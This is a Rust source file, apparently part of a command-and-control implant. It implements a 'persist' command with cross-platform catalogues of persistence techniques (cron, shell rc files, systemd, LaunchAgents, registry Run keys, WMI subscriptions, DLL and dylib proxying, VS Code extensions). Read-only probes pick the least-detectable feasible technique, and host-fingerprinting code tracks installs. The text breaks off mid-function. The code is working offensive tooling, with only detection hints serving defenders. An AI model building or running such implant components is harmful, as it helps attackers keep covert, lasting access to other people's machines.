//! `persist`: the verb surface, and the read-only `probe` verb.
//!
//! The contract is `core-rs/testdata/persist-vectors.json`, a byte-identical
//! copy of `pkg/command/testdata/persist-vectors.json`; a Go test compares the
//! two.
//!
//! # WIRED INTO THE DISPATCH, and this heading said the opposite
//!
//! `persist` IS carried and IS dispatched — `commands.rs` lists it and routes
//! it to [`persist`]. A test named `persist_apply_is_reachable_from_the_dispatch`
//! asserts exactly that.
//!
//! THIS COMMENT CLAIMED THE OPPOSITE until 2026-11-30, and
//! that "the core answers it with the not-carried refusal". Both were false,
//! and the second was worse than stale: `core-rs/tests/refusal.rs` now FORBIDS
//! a not-carried vector for a carried command, so the sentence described
//! behaviour a guard rejects. `persist_apply.rs` already wrote this up, named
//! the commit that falsified it, and said "the wrong reason protecting the gap
//! better than no reason would have" — then fixed its own copy and left this
//! one and `tests/persist.rs`'s. Found by review 2026-11-30.
//!
//! WHAT IS STILL INCOMPLETE, which is the true version of the old warning:
//! `probe_all` advertises `vscode-extension-<goos>` with a risk level on every
//! platform, and `apply` answers `no such executor "vscode-extension"`. So one
//! binary catalogues a technique and then refuses it by a name the catalogue
//! does not use. That is recorded at `persist_apply.rs`'s head with the reason
//! it was not papered over, and now that `persist` IS dispatched an operator
//! can reach it.
//!
//! A persistence primitive is the one place a half-truth costs the most:
//! cleanup depends on knowing exactly what landed on the host.
//!
//! # What this piece pins
//!
//! - How a verb is recognised, and that an unknown one is NOT an error.
//! - The probe catalogue: each technique's name, risk level and detection hint,
//!   which is what an operator chooses by and what a detection engineer builds
//!   from.
//! - `render_probes`'s alignment and marks, and `recommend`'s two shapes.

use std::path::{Path, PathBuf};

pub const USAGE: &str =
    "usage: persist install|remove|status|probe|apply|revert|verify|probe-locator|scan|facts";

/// The verbs the command answers.
///
/// CASE-SENSITIVE, unlike every flag on this surface: `INSTALL` is unknown and
/// gets the usage line. Recorded because the inconsistency is the reference's.
pub const KNOWN_VERBS: &[&str] = &[
    "apply",
    "facts",
    "install",
    "probe",
    "probe-locator",
    "remove",
    "revert",
    "scan",
    "status",
    "verify",
];

/// The shared answer for every proxy row the catalogue carries.
///
/// `probe_all` takes no arguments, so it sees neither a hijack position nor a
/// host binary — the two inputs this family needs to answer feasibility at all.
/// Reporting `true` would be a confident yes with no basis; reporting `false`
/// with no reason would grey out a row that may be the best technique on the
/// host, with nothing telling the operator why.
///
/// MEASURED FROM THE REFERENCE, not written: it is
/// `proxyFeasibilityUnprobeableReason` at `pkg/command/persist_probe.go`,
/// character for character. It was a hand-copied constant for the branch's whole
/// life, with each side asserting only that its own rows matched its own
/// sentence; `persist-vectors.json` carries both reasons now, so a drift in
/// either fails a test instead of changing what an operator reads.
pub const PROXY_UNPROBEABLE: &str =
    "needs a dllhunt/dylibscan finding; feasibility is per-position and is answered by probe-locator";

/// The shared answer for every `vscode-extension` row the catalogue carries.
///
/// THE SAME STRUCTURAL GAP AS [`PROXY_UNPROBEABLE`], which is why it is a second
/// constant and not a second sentence: `probe_all` takes no arguments, so it has
/// no publisher, name or version to derive an extension locator from, and the
/// locator is what answers feasibility — including whether the slot is already
/// occupied. Reporting `true` would be a yes with no basis; `false` with no
/// reason would grey out a row that may still be the best technique on the host.
///
/// MEASURED FROM THE REFERENCE, not written: it is
/// `vscodeExtFeasibilityUnprobeableReason` at `pkg/command/persist_probe.go`,
/// character for character, and the vectors hold both sides to it.
pub const VSCODE_EXT_UNPROBEABLE: &str =
    "needs publisher/name/version to derive a locator; feasibility is answered by probe-locator";

/// Linux's technique catalogue: name, risk level, detection hint.
///
/// COMPILED ON EVERY PLATFORM, not just its own. The catalogue is DATA — the
/// names an operator chooses by and the hints a detection engineer builds from — and
/// only the feasibility CHECKS are platform code. Gating the table too would mean a
/// Mac could not verify the Linux or Windows rows at all, which is most of them.
pub const LINUX_CATALOGUE: &[(&str, &str, &str)] = &[
    (
        "crontab-user",
        "medium",
        "auditd watch on /var/spool/cron; T1053.003",
    ),
    (
        "bashrc",
        "medium",
        "shell rc integrity monitoring; T1546.004",
    ),
    (
        "zshrc",
        "medium",
        "shell rc integrity monitoring; T1546.004",
    ),
    (
        "systemd-user",
        "low",
        "new user .service unit; systemctl --user; T1543.002",
    ),
    (
        "systemd-system",
        "medium",
        "new /etc/systemd/system unit; T1543.002",
    ),
    (
        "xdg-autostart",
        "medium",
        "new .desktop in autostart; T1547.013",
    ),
    ("rc-local", "high", "rc.local modification; T1037"),
    (
        "ssh-authorized",
        "medium",
        "authorized_keys change; T1098.004",
    ),
    (
        "vscode-extension-linux",
        "medium",
        "package.json + extension dir dropped under a known VS Code extensions root, plus an \
         extensions.json entry; T1176.002",
    ),
];

/// macOS's technique catalogue.
///
/// COMPILED ON EVERY PLATFORM, not just its own. The catalogue is DATA — the
/// names an operator chooses by and the hints a detection engineer builds from — and
/// only the feasibility CHECKS are platform code. Gating the table too would mean a
/// Mac could not verify the Linux or Windows rows at all, which is most of them.
pub const DARWIN_CATALOGUE: &[(&str, &str, &str)] = &[
    (
        "launchd-user-agent",
        "low",
        "new user LaunchAgent plist; T1543.001",
    ),
    (
        "launchd-global-agent",
        "medium",
        "new /Library/LaunchAgents plist; T1543.001",
    ),
    (
        "launchd-daemon",
        "high",
        "new LaunchDaemon plist; T1543.004",
    ),
    (
        "login-items",
        "medium",
        "SMLoginItem / login-item change; T1547.015",
    ),
    (
        "zshrc",
        "medium",
        "shell rc integrity monitoring; T1546.004",
    ),
    ("crontab-user", "medium", "cron job creation; T1053.003"),
    (
        "dylib-proxy-weak",
        "medium",
        "proxy dylib written at a hijack position; T1574.004",
    ),
    (
        "dylib-proxy-replace",
        "high",
        "genuine dylib renamed aside, proxy dylib written in its place; T1574.004",
    ),
    (
        "vscode-extension-darwin",
        "medium",
        "package.json + extension dir dropped under a known VS Code extensions root, plus an \
         extensions.json entry; T1176.002",
    ),
];

/// Windows's technique catalogue.
///
/// COMPILED ON EVERY PLATFORM, not just its own. The catalogue is DATA — the
/// names an operator chooses by and the hints a detection engineer builds from — and
/// only the feasibility CHECKS are platform code. Gating the table too would mean a
/// Mac could not verify the Linux or Windows rows at all, which is most of them.
pub const WINDOWS_CATALOGUE: &[(&str, &str, &str)] = &[
    (
        "registry-run-hkcu",
        "medium",
        "autoruns HKCU Run value; T1547.001",
    ),
    (
        "registry-run-hklm",
        "medium",
        "autoruns HKLM Run value; T1547.001",
    ),
    (
        "schtasks-onlogon",
        "medium",
        "new scheduled task; T1053.005",
    ),
    ("service", "high", "new service install; T1543.003"),
    (
        "wmi-subscription",
        "high",
        "__EventFilter/CommandLineEventConsumer; T1546.003",
    ),
    ("bits-job", "medium", "long-lived BITS job; T1197"),
    ("startup-folder", "low", "new .lnk in Startup; T1547.001"),
    (
        "dll-proxy-phantom",
        "medium",
        "proxy DLL written at a hijack position; T1574.001",
    ),
    (
        "dll-proxy-replace",
        "high",
        "genuine DLL renamed aside, proxy DLL written in its place; T1574.001",
    ),
    (
        "vscode-extension-windows",
        "medium",
        "package.json + extension dir dropped under a known VS Code extensions root, plus an \
         extensions.json entry; T1176.002",
    ),
];

/// Split `args` into a verb and the rest.
///
/// The verb is everything up to the first space, TAB or newline — a tab matters
/// because the console may send one. The whole string is trimmed first, so
/// padding does not become a verb, and nothing but whitespace gives an empty
/// verb, which is the usage path.
pub fn split_subcommand(args: &str) -> (&str, &str) {
    let args = args.trim();
    match args.find([' ', '\t', '\n']) {
        Some(i) => (&args[..i], args[i..].trim()),
        None => (args, ""),
    }
}

/// Is `verb` one the command answers?
pub fn is_known_verb(verb: &str) -> bool {
    KNOWN_VERBS.contains(&verb)
}

/// The feasibility of one persistence technique at the CURRENT privilege level.
///
/// Probing is strictly READ-ONLY: each probe inspects permissions, binary
/// availability and preconditions. It never writes a file, edits a crontab, adds
/// a registry value or registers a service — it answers "would install succeed
/// here?" without leaving artefacts.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProbeResult {
    pub name: String,
    pub feasible: bool,
    pub reason: String,
    pub risk_level: String,
    pub detection: String,
}

/// One result, with its risk and detection hint taken FROM the catalogue by
/// name rather than repeated at the call site.
///
/// The repetition is what let a hand-written hint diverge from the reference's
/// once already — the vectors caught it, and this removes the second copy that
/// made it possible.
fn probe(
    catalogue: &[(&str, &str, &str)],
    name: &str,
    feasible: bool,
    reason: String,
) -> ProbeResult {
    let (_, risk, detection) = catalogue
        .iter()
        .find(|(n, _, _)| *n == name)
        .copied()
        .unwrap_or_else(|| panic!("{name} is probed but is not in the catalogue"));
    ProbeResult {
        name: name.into(),
        feasible,
        reason,
        risk_level: risk.into(),
        detection: detection.into(),
    }
}

fn reason_if(ok: bool, yes: &str, no: &str) -> String {
    if ok {
        yes.into()
    } else {
        no.into()
    }
}

/// Go's `runtime.GOOS`, which is NOT Rust's `env::consts::OS`.
///
/// Rust says `macos` where Go says `darwin`. The probe output carries this
/// string in its first line, so a port using Rust's spelling would produce
/// `persist probe (macos)` where every Go rascal produces `persist probe
/// (darwin)` — a one-word difference in a line an operator greps.
pub fn goos() -> &'static str {
    match std::env::consts::OS {
        "macos" => "darwin",
        other => other,
    }
}

/// Format probe results the way the reference does.
///
/// The names are COLUMN-ALIGNED to the longest one, and feasibility is marked
/// with U+2713 and U+2717. A recommendation line is appended only when there is
/// one: an empty recommendation must not render as a blank line an operator
/// could read as a technique.
pub fn render_probes(results: &[ProbeResult]) -> String {
    render_probes_for(goos(), results)
}

/// [`render_probes`] with the platform as a PARAMETER rather than read from the
/// build.
///
/// IT EXISTS SO THE PLATFORM NAME IS NOT THE ONE THING A TEST CANNOT VARY. The
/// first line carries the platform, so a conformance vector produced on one host
/// could only be replayed on that host — and this core's Linux and Windows
/// renderings would then be checked on Linux and Windows alone, which on this
/// repo's hosts means never. Everything else here is already
/// platform-independent; this makes the whole function so, and the Go reference
/// grew the same split for the same reason.
pub fn render_probes_for(goos: &str, results: &[ProbeResult]) -> String {
    let mut b = format!("persist probe ({goos})\n");
    let width = results
        .iter()
        .map(|r| r.name.chars().count())
        .max()
        .unwrap_or(0);
    for r in results {
        let mark = if r.feasible { "✓" } else { "✗" };
        // Go's `%-*s` pads to a RUNE count for ASCII names; every technique
        // name here is ASCII, so char count and byte count agree.
        //
        // AND THAT IS NOW CHECKED rather than stated: it was true of the three
        // catalogues and guarded by nothing (review A-M5), so a technique named
        // with a non-ASCII character — a dash that is really U+2011, say, which
        // is exactly the kind of thing a copy-paste produces — would misalign
        // every row after it on one side and not the other. `{:<width$}` counts
        // CHARS in Rust and `%-*s` counts BYTES in Go, so the two disagree the
        // moment a name leaves ASCII. Pinned by
        // `every_catalogue_name_is_ascii_so_the_two_padding_rules_agree`.
        b.push_str(&format!(
            "  {} {:<width$} — {} [risk: {}]\n",
            mark,
            r.name,
            r.reason,
            r.risk_level,
            width = width
        ));
    }
    let rec = recommend(results);
    if !rec.is_empty() {
        b.push_str(&format!("  Recommended: {rec}\n"));
    }
    b.trim_end_matches('\n').to_string()
}

/// The least-noisy feasible technique.
///
/// TWO SHAPES FROM ONE FUNCTION: the first feasible technique whose risk is
/// `low` is returned WITH its detection hint in parentheses; failing that, the
/// first feasible technique's NAME ALONE, with no hint. With nothing feasible it
/// returns the empty string, and [`render_probes`] then emits no line at all.
pub fn recommend(results: &[ProbeResult]) -> String {
    let mut first_feasible = "";
    for r in results {
        if !r.feasible {
            continue;
        }
        if first_feasible.is_empty() {
            first_feasible = &r.name;
        }
        if r.risk_level == "low" {
            return format!("{} ({})", r.name, r.detection);
        }
    }
    first_feasible.to_string()
}

// ── The host checks every platform's probes share ────────────────────────────

// THE FIVE HELPERS BELOW ARE UNUSED ON WINDOWS, and that is marked rather than
// silenced globally. Windows's probe set answers from `binary_exists` and
// `%APPDATA%`, and its install paths are absolute constants — so none of
// writable/dir_creatable/is_root/home/home_or is reachable there. A blanket
// `allow(dead_code)` would also hide a helper that became dead on LINUX, which
// is a platform this core actually runs on.

/// Is `path` writable by the current user?
#[cfg(unix)]
#[cfg_attr(target_os = "windows", allow(dead_code))]
fn writable(path: &Path) -> bool {
    use std::ffi::CString;
    let Ok(c) = CString::new(path.as_os_str().as_encoded_bytes()) else {
        return false;
    };
    unsafe { libc::access(c.as_ptr(), libc::W_OK) == 0 }
}

#[cfg(not(unix))]
#[cfg_attr(target_os = "windows", allow(dead_code))]
fn writable(path: &Path) -> bool {
    // No access(2). A file is taken as writable when it is not read-only, which
    // is weaker — and the Windows probes do not use this helper.
    std::fs::metadata(path)
        .map(|m| !m.permissions().readonly())
        .unwrap_or(false)
}

/// Could a not-yet-existing directory be created?
///
/// Walks up to the nearest existing ancestor and tests write permission there.
/// READ-ONLY: it never creates anything.
#[cfg_attr(target_os = "windows", allow(dead_code))]
pub fn dir_creatable_for(path: &Path) -> bool {
    let mut p = path.to_path_buf();
    loop {
        if p.exists() {
            return writable(&p);
        }
        match p.parent() {
            Some(parent) if parent != p => p = parent.to_path_buf(),
            _ => return false,
        }
    }
}

#[cfg(unix)]
#[cfg_attr(target_os = "windows", allow(dead_code))]
fn is_root() -> bool {
    unsafe { libc::geteuid() == 0 }
}

#[cfg(not(unix))]
#[cfg_attr(target_os = "windows", allow(dead_code))]
fn is_root() -> bool {
    false
}

/// Is `name` an executable on PATH? A LOOKUP, never an execution.
fn binary_exists(name: &str) -> bool {
    let Some(path) = std::env::var_os("PATH") else {
        return false;
    };
    std::env::split_paths(&path).any(|dir| {
        let c = dir.join(name);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::metadata(&c)
                .map(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
                .unwrap_or(false)
        }
        #[cfg(not(unix))]
        {
            c.is_file() || c.with_extension("exe").is_file()
        }
    })
}

#[cfg_attr(target_os = "windows", allow(dead_code))]
fn home() -> Option<PathBuf> {
    std::env::var_os("HOME")
        .filter(|h| !h.is_empty())
        .map(PathBuf::from)
}

/// Run every persistence probe for this platform.
pub fn probe_all() -> Vec<ProbeResult> {
    platform_probes()
}

#[cfg(target_os = "linux")]
fn platform_probes() -> Vec<ProbeResult> {
    let home = home();
    let root = is_root();
    let mut out = Vec::new();

    let crontab = binary_exists("crontab");
    out.push(probe(
        LINUX_CATALOGUE,
        "crontab-user",
        crontab,
        reason_if(
            crontab,
            "crontab binary present",
            "crontab not found in PATH",
        ),
    ));

    for (name, file, yes, no) in [
        (
            "bashrc",
            ".bashrc",
            "~/.bashrc writable/creatable",
            "~/.bashrc not writable",
        ),
        (
            "zshrc",
            ".zshrc",
            "~/.zshrc writable/creatable",
            "~/.zshrc not writable",
        ),
    ] {
        let ok = home
            .as_ref()
            .map(|h| {
                let p = h.join(file);
                writable(&p) || dir_creatable_for(&p)
            })
            .unwrap_or(false);
        out.push(probe(LINUX_CATALOGUE, name, ok, reason_if(ok, yes, no)));
    }

    let sysd_user = home
        .as_ref()
        .map(|h| dir_creatable_for(&h.join(".config").join("systemd").join("user")))
        .unwrap_or(false);
    out.push(probe(
        LINUX_CATALOGUE,
        "systemd-user",
        sysd_user,
        reason_if(
            sysd_user,
            "~/.config/systemd/user creatable, no root needed",
            "~/.config not writable",
        ),
    ));

    let sysd_sys = root && binary_exists("systemctl");
    out.push(probe(
        LINUX_CATALOGUE,
        "systemd-system",
        sysd_sys,
        reason_if(
            sysd_sys,
            "root + systemctl present",
            "requires root (euid != 0)",
        ),
    ));

    let autostart = home
        .as_ref()
        .map(|h| dir_creatable_for(&h.join(".config").join("autostart")))
        .unwrap_or(false);
    out.push(probe(
        LINUX_CATALOGUE,
        "xdg-autostart",
        autostart,
        reason_if(
            autostart,
            "~/.config/autostart creatable",
            "~/.config/autostart not writable",
        ),
    ));

    let rc_local = root && writable(Path::new("/etc/rc.local"));
    out.push(probe(
        LINUX_CATALOGUE,
        "rc-local",
        rc_local,
        reason_if(
            rc_local,
            "/etc/rc.local writable as root",
            "requires root + writable /etc/rc.local",
        ),
    ));

    let ssh = home
        .as_ref()
        .map(|h| dir_creatable_for(&h.join(".ssh")))
        .unwrap_or(false);
    out.push(probe(
        LINUX_CATALOGUE,
        "ssh-authorized",
        ssh,
        reason_if(ssh, "~/.ssh creatable/writable", "~/.ssh not writable"),
    ));

    // vscode-extension-linux, LAST, because `recommend` returns the first feasible
    // row and this one never is. See VSCODE_EXT_UNPROBEABLE.
    out.push(probe(
        LINUX_CATALOGUE,
        "vscode-extension-linux",
        false,
        VSCODE_EXT_UNPROBEABLE.into(),
    ));
    out
}

#[cfg(target_os = "macos")]
fn platform_probes() -> Vec<ProbeResult> {
    let home = home();
    let root = is_root();
    let mut out = Vec::new();

    let user_agents = home
        .as_ref()
        .map(|h| dir_creatable_for(&h.join("Library").join("LaunchAgents")))
        .unwrap_or(false);
    out.push(probe(
        DARWIN_CATALOGUE,
        "launchd-user-agent",
        user_agents,
        reason_if(
            user_agents,
            "~/Library/LaunchAgents creatable, no root needed",
            "~/Library/LaunchAgents not writable",
        ),
    ));

    let global = root && dir_creatable_for(Path::new("/Library/LaunchAgents"));
    out.push(probe(
        DARWIN_CATALOGUE,
        "launchd-global-agent",
        global,
        reason_if(
            global,
            "root + /Library/LaunchAgents writable",
            "requires root",
        ),
    ));

    let daemons = root && dir_creatable_for(Path::new("/Library/LaunchDaemons"));
    out.push(probe(
        DARWIN_CATALOGUE,
        "launchd-daemon",
        daemons,
        reason_if(
            daemons,
            "root + /Library/LaunchDaemons writable",
            "requires root",
        ),
    ));

    let osascript = binary_exists("osascript");
    out.push(probe(
        DARWIN_CATALOGUE,
        "login-items",
        osascript,
        reason_if(
            osascript,
            "osascript present (System Events login item)",
            "osascript not found",
        ),
    ));

    let zshrc = home
        .as_ref()
        .map(|h| {
            let p = h.join(".zshrc");
            writable(&p) || dir_creatable_for(&p)
        })
        .unwrap_or(false);
    out.push(probe(
        DARWIN_CATALOGUE,
        "zshrc",
        zshrc,
        reason_if(
            zshrc,
            "~/.zshrc writable/creatable",
            "~/.zshrc not writable",
        ),
    ));

    let crontab = binary_exists("crontab");
    out.push(probe(
        DARWIN_CATALOGUE,
        "crontab-user",
        crontab,
        reason_if(
            crontab,
            "crontab binary present",
            "crontab not found in PATH",
        ),
    ));

    // The two proxy rows: unprobeable without a finding. See PROXY_UNPROBEABLE.
    out.push(probe(
        DARWIN_CATALOGUE,
        "dylib-proxy-weak",
        false,
        PROXY_UNPROBEABLE.into(),
    ));
    out.push(probe(
        DARWIN_CATALOGUE,
        "dylib-proxy-replace",
        false,
        PROXY_UNPROBEABLE.into(),
    ));

    // vscode-extension-darwin, LAST, because `recommend` returns the first feasible
    // row and this one never is. See VSCODE_EXT_UNPROBEABLE.
    out.push(probe(
        DARWIN_CATALOGUE,
        "vscode-extension-darwin",
        false,
        VSCODE_EXT_UNPROBEABLE.into(),
    ));
    out
}

#[cfg(target_os = "windows")]
fn platform_probes() -> Vec<ProbeResult> {
    let mut out = Vec::new();

    // UNVERIFIED ON ANY HOST AVAILABLE TO THIS BRANCH. Nothing Rust has been
    // run on Windows in this project, and the attended Windows run is gated.
    // The checks are the reference's, transcribed with its reasons; what is NOT
    // claimed is that they have been observed.
    let reg = binary_exists("reg");
    out.push(probe(
        WINDOWS_CATALOGUE,
        "registry-run-hkcu",
        reg,
        reason_if(
            reg,
            "HKCU\\...\\Run writable by current user",
            "reg.exe not found",
        ),
    ));
    out.push(probe(
        WINDOWS_CATALOGUE,
        "registry-run-hklm",
        false,
        "requires admin (elevation not probed)".into(),
    ));

    let schtasks = binary_exists("schtasks");
    out.push(probe(
        WINDOWS_CATALOGUE,
        "schtasks-onlogon",
        schtasks,
        reason_if(
            schtasks,
            "schtasks present (ONLOGON, current user)",
            "schtasks not found",
        ),
    ));
    out.push(probe(
        WINDOWS_CATALOGUE,
        "service",
        false,
        "requires admin (elevation not probed)".into(),
    ));
    out.push(probe(
        WINDOWS_CATALOGUE,
        "wmi-subscription",
        false,
        "requires admin (elevation not probed)".into(),
    ));

    let bits = binary_exists("bitsadmin") || binary_exists("powershell");
    out.push(probe(
        WINDOWS_CATALOGUE,
        "bits-job",
        bits,
        reason_if(
            bits,
            "bitsadmin/powershell present",
            "no BITS tooling found",
        ),
    ));

    let startup_ok = std::env::var_os("APPDATA")
        .filter(|v| !v.is_empty())
        .map(|appdata| {
            PathBuf::from(appdata)
                .join("Microsoft")
                .join("Windows")
                .join("Start Menu")
                .join("Programs")
                .join("Startup")
                .exists()
        })
        .unwrap_or(false);
    out.push(probe(
        WINDOWS_CATALOGUE,
        "startup-folder",
        startup_ok,
        reason_if(
            startup_ok,
            "user Startup folder exists",
            "Startup folder not found",
        ),
    ));

    out.push(probe(
        WINDOWS_CATALOGUE,
        "dll-proxy-phantom",
        false,
        PROXY_UNPROBEABLE.into(),
    ));
    out.push(probe(
        WINDOWS_CATALOGUE,
        "dll-proxy-replace",
        false,
        PROXY_UNPROBEABLE.into(),
    ));

    // vscode-extension-windows, LAST, because `recommend` returns the first feasible
    // row and this one never is. See VSCODE_EXT_UNPROBEABLE.
    out.push(probe(
        WINDOWS_CATALOGUE,
        "vscode-extension-windows",
        false,
        VSCODE_EXT_UNPROBEABLE.into(),
    ));
    out
}

#[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
fn platform_probes() -> Vec<ProbeResult> {
    // ONE INFEASIBLE RESULT rather than pretending techniques are available:
    // an empty list would render as a probe that found nothing wrong.
    vec![ProbeResult {
        name: "unsupported".into(),
        feasible: false,
        reason: format!("no persistence probes implemented for {}", goos()),
        risk_level: "low".into(),
        detection: "n/a".into(),
    }]
}

// ── `facts`: the four host fields a fingerprint is derived from ──────────────
//
// The contract is `core-rs/testdata/persist-facts-vectors.json`.
//
// WHY STABILITY IS THE WHOLE POINT. The console keys every install's ledger row
// on a fingerprint of these four fields. A field that changes between boots
// silently orphans the row — and two hosts sharing a hostname (two containers
// from one image is the common case) collide under a hostname-only key, so
// `remove` acting on the colliding fingerprint can delete the OTHER host's
// artefact. That is teardown touching something it did not create, reached
// without the operator doing anything wrong.

/// Go's `runtime.GOARCH`, which is NOT Rust's `env::consts::ARCH`.
///
/// EVERY ONE OF THE SIX TARGETS DIFFERS in at least one half: Rust says
/// `x86_64` where Go says `amd64`, `aarch64` where Go says `arm64`, and `macos`
/// where Go says `darwin`. `boot-platform` feeds a fingerprint, so a port using
/// Rust's spelling produces a DIFFERENT fingerprint for the same host — and
/// every ledger row a Go rascal wrote then points at nothing.
///
/// Only the architectures this core is built for are mapped. Anything else is
/// passed through: a wrong-but-unmapped name on a target nobody builds is a
/// smaller lie than a guess at Go's spelling for it.
pub fn goarch() -> &'static str {
    match std::env::consts::ARCH {
        "x86_64" => "amd64",
        "aarch64" => "arm64",
        other => other,
    }
}

/// `GOOS/GOARCH`, in Go's spelling.
///
/// Stable across every reboot of a given machine running a given binary —
/// "boot" names what the implant was built for, not anything that varies at
/// boot time — and always available, with no failure mode to report.
pub fn boot_platform() -> String {
    format!("{}/{}", goos(), goarch())
}

/// Where Linux keeps its one portable, persistent machine identifier.
pub const MACHINE_ID_PATH: &str = "/etc/machine-id";

/// The machine id, or the empty string.
///
/// AN EMPTY ANSWER IS FIRST-CLASS, never an error: a container has no
/// machine-id. Nor is a platform-specific identifier guessed at — Windows's
/// MachineGuid and macOS's IOPlatformUUID are deliberately not read, because
/// the reference does not read them and a field that two implementations fill
/// differently is a field that fingerprints two hosts as one.
pub fn machine_id() -> String {
    if cfg!(target_os = "linux") {
        std::fs::read_to_string(MACHINE_ID_PATH)
            .map(|s| s.trim().to_string())
            .unwrap_or_default()
    } else {
        String::new()
    }
}

/// The interface families that are virtual, ephemeral or deliberately
/// randomised — none of them a stable physical identity.
///
/// NOT DECORATION. Real passes picked the wrong interface before this existed:
/// `anpi0` over `en0` on a Mac, and a `dummy0` MAC — generated fresh at module
/// load — on Linux. Several families here are created and destroyed by a DAEMON
/// rather than by hardware, and AWDL's address rotates. All of them are the
/// "changes between boots" failure this field exists to avoid.
pub const VIRTUAL_PREFIXES: &[&str] = &[
    "docker",
    "br-",
    "bridge",
    "veth",
    "virbr",
    "vmnet",
    "vmenet",
    "anpi",
    "ap",
    "awdl",
    "llw",
    "utun",
    "tap",
    "cni",
    "flannel",
    "zt",
    "tailscale",
    "dummy",
];

/// Is `name` in a known-virtual family?
///
/// A case-insensitive PREFIX match, because the trailing digits or hex suffix
/// vary per instance (`docker0`, `veth3f2a91c`, `br-f00dcafef00d`).
///
/// KNOWN OVER-REACH, recorded rather than left to be discovered: `ap` matches
/// any name starting with those two letters, so a real interface called
/// `apple-nic` would be skipped. The vectors carry that row.
pub fn looks_virtual(name: &str) -> bool {
    let lower = name.to_lowercase();
    VIRTUAL_PREFIXES.iter().any(|p| lower.starts_with(p))
}

/// One network interface, as the selection rule sees it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Iface {
    pub name: String,
    /// Lowercase hex octets joined by ':', or empty when the interface has none.
    pub mac: String,
    pub loopback: bool,
}

/// Pick the primary MAC.
///
/// THE RULE IS THE LOWEST INTERFACE NAME among non-loopback interfaces that
/// carry a hardware address, after the virtual denylist — NOT the lowest index.
/// An index is assigned in registration order at each boot and is not
/// guaranteed to repeat for the same device: a USB NIC enumerated before the
/// onboard one on one boot and after it on the next is enough to change it.
///
/// Returning the empty string when nothing survives is deliberate. A virtual
/// interface's unstable address would be a worse answer than none, and a port
/// that fell back to one would key a ledger row on something that moves.
pub fn primary_mac_from(ifaces: &[Iface]) -> String {
    let mut best_name = "";
    let mut best_mac = String::new();
    for i in ifaces {
        if i.loopback || i.mac.is_empty() || looks_virtual(&i.name) {
            continue;
        }
        if best_name.is_empty() || i.name.as_str() < best_name {
            best_name = &i.name;
            best_mac = i.mac.to_lowercase();
        }
    }
    best_mac
}

/// Enumerate this host's interfaces.
///
/// Linux reads sysfs, which is simpler and more honest than a netlink dance for
/// two fields. macOS uses `getifaddrs`, because there is no sysfs. Nothing else
/// is implemented, and such a host reports no primary MAC rather than a guess.
#[cfg(target_os = "linux")]
pub fn interfaces() -> Vec<Iface> {
    const IFF_LOOPBACK: u64 = 0x8;
    let mut out = Vec::new();
    let Ok(dir) = std::fs::read_dir("/sys/class/net") else {
        return out;
    };
    for e in dir.flatten() {
        let name = e.file_name().to_string_lossy().into_owned();
        let base = e.path();
        // sysfs already renders the address as lowercase hex joined by ':',
        // which is exactly the form the fingerprint must see.
        let mac = std::fs::read_to_string(base.join("address"))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        // An all-zero address is no address: a dummy or a down tunnel reports
        // 00:00:00:00:00:00, which is not an identity.
        let mac = if mac.chars().all(|c| c == '0' || c == ':') {
            String::new()
        } else {
            mac
        };
        let flags = std::fs::read_to_string(base.join("flags"))
            .ok()
            .and_then(|s| u64::from_str_radix(s.trim().trim_start_matches("0x"), 16).ok())
            .unwrap_or(0);
        out.push(Iface {
            name,
            mac,
            loopback: flags & IFF_LOOPBACK != 0,
        });
    }
    out
}

#[cfg(target_os = "macos")]
pub fn interfaces() -> Vec<Iface> {
    let mut out = Vec::new();
    let mut head: *mut libc::ifaddrs = std::ptr::null_mut();
    if unsafe { libc::getifaddrs(&mut head) } != 0 {
        return out;
    }
    let mut cur = head;
    while !cur.is_null() {
        let ifa = unsafe { &*cur };
        cur = ifa.ifa_next;
        if ifa.ifa_name.is_null() || ifa.ifa_addr.is_null() {
            continue;
        }
        let name = unsafe { std::ffi::CStr::from_ptr(ifa.ifa_name) }
            .to_string_lossy()
            .into_owned();
        let loopback = ifa.ifa_flags as i32 & libc::IFF_LOOPBACK != 0;
        // Only the link-level entry carries a hardware address; the AF_INET
        // entries for the same interface do not, and taking one of those would
        // report every interface as having no MAC.
        let sa = unsafe { &*ifa.ifa_addr };
        let mac = if sa.sa_family as i32 == libc::AF_LINK {
            let dl = ifa.ifa_addr as *const libc::sockaddr_dl;
            let dl = unsafe { &*dl };
            let start = dl.sdl_nlen as usize;
            let len = dl.sdl_alen as usize;
            if len == 0 || start + len > dl.sdl_data.len() {
                String::new()
            } else {
                dl.sdl_data[start..start + len]
                    .iter()
                    .map(|b| format!("{:02x}", *b as u8))
                    .collect::<Vec<_>>()
                    .join(":")
            }
        } else {
            String::new()
        };
        // getifaddrs returns several entries per interface. Keep the one that
        // carries an address, and the name either way so the denylist can see
        // it — a later AF_LINK entry must not be lost behind an AF_INET one.
        if let Some(existing) = out.iter_mut().find(|i: &&mut Iface| i.name == name) {
            if existing.mac.is_empty() && !mac.is_empty() {
                existing.mac = mac;
            }
            continue;
        }
        out.push(Iface {
            name,
            mac,
            loopback,
        });
    }
    unsafe { libc::freeifaddrs(head) };
    out
}

#[cfg(not(any(target_os = "linux", target_os = "macos")))]
pub fn interfaces() -> Vec<Iface> {
    // Not implemented here. Windows's enumeration arrives with the proxy piece;
    // until then this host reports no primary MAC, which is the field's own
    // first-class empty answer rather than a guess.
    Vec::new()
}

/// This host's primary MAC.
pub fn primary_mac() -> String {
    primary_mac_from(&interfaces())
}

/// The wire form `persist facts` answers with.
///
/// FOUR FIELDS IN A FIXED ORDER. The parser reads them positionally, so a reply
/// with the fields in any other order is refused rather than silently
/// reordered — and any value may be empty, which is the field's own answer and
/// not malformed input.
pub fn facts_reply(
    machine_id: &str,
    hostname: &str,
    boot_platform: &str,
    primary_mac: &str,
) -> String {
    // ONE encoder, in persistwire where the rest of the wire protocol lives. A
    // second copy of this format string is how the command and the protocol
    // come to disagree about a field order the parser reads positionally.
    crate::persistwire::encode_facts_reply(machine_id, hostname, boot_platform, primary_mac)
}

/// `persist facts`.
///
/// TAKES NO PARAMS, and says so with the flags echoed back so the operator sees
/// what was rejected. Unlike apply/revert/verify, this is a question about the
/// HOST and not about a technique.
pub fn facts(args: &str) -> Result<String, String> {
